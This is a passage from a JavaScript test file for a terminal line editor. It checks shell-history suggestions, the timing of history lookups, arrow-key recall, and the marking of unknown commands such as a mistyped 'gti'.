  assert.equal(box.line.view.suggestion, "", "the prompt is another one");
});

test("who does not want suggestions gets none from the shell's history", async (t) => {
  const box = await Box.open(t, "git");
  box.can = KNOWS;
  box.suggests = false;
  box.line.learns(knows({ command: "git checkout main", further: true }));
  box.wait(2000);
  assert.deepEqual([box.line.view.suggestion, box.recalled], ["", []]);
  assert.equal(await box.line.recall(1, "git"), false);
});

test("a long history is looked through in a pause, and once", async (t) => {
  const box = await Box.open(t, "git");
  box.can = KNOWS;
  box.line.learns(knows({ further: true }));
  box.wait(200);
  assert.deepEqual(box.recalled, []);
  await box.type("x").answer();
  box.wait(200);
  assert.deepEqual(box.recalled, [], "somebody types");
  box.wait(100).wait(500);
  assert.deepEqual(box.recalled, [null]);
  // What came at once may be a paste, after which the shell waits for a key.
  const pasted = await Box.open(t);
  pasted.can = KNOWS;
  await pasted.write("gti status");
  pasted.wait(1).wait(300).wait(300);
  assert.deepEqual(pasted.recalled, [null]);
  // Not where something else may have the keys.
  const runs = await Box.open(t, "git");
  runs.can = KNOWS;
  runs.runs = true;
  runs.line.learns(knows({ further: true }));
  runs.wait(1000);
  assert.deepEqual([runs.recalled, await runs.line.recall(1, "a")], [[], false]);
});

test("a key that the shell counts by is not parted from the next one by a question", async (t) => {
  const box = await Box.open(t, "git");
  box.can = KNOWS;
  // The arrow of many a set-up goes on to the next command that begins with `git`.
  for (const line of ["git three a b", "git two a b"]) {
    box.key("\x1b[A");
    await box.write(`\r${PROMPT}${line}\x1b[K`);
    box.line.learns(knows({ further: true }));
    box.wait(300).wait(300);
    assert.deepEqual(box.recalled, [], line);
  }
  // Once somebody types there is a line to look for again.
  await box.type("x").answer();
  box.line.learns(knows({ further: true }));
  box.wait(300).wait(300);
  assert.deepEqual(box.recalled, [null]);
});

test("a command the shell does not know is marked once it is whole", async (t) => {
  const box = await Box.open(t, "gti");
  box.line.learns(knows({ unknown: new Set(["gti"]) }));
  assert.deepEqual(box.line.view.unknown, []);
  box.wait(600);
  assert.deepEqual(box.line.view.unknown, []);
  box.wait(200);
  assert.deepEqual(box.line.view.unknown, [0]);
  await box.key(BACKSPACE).answer();
  assert.deepEqual(box.line.view.unknown, []);
  await box.type("i s").answer();
  assert.deepEqual(box.line.view.unknown, [0]);
  box.line.learns(knows({}));
  assert.deepEqual(box.line.view.unknown, []);
});
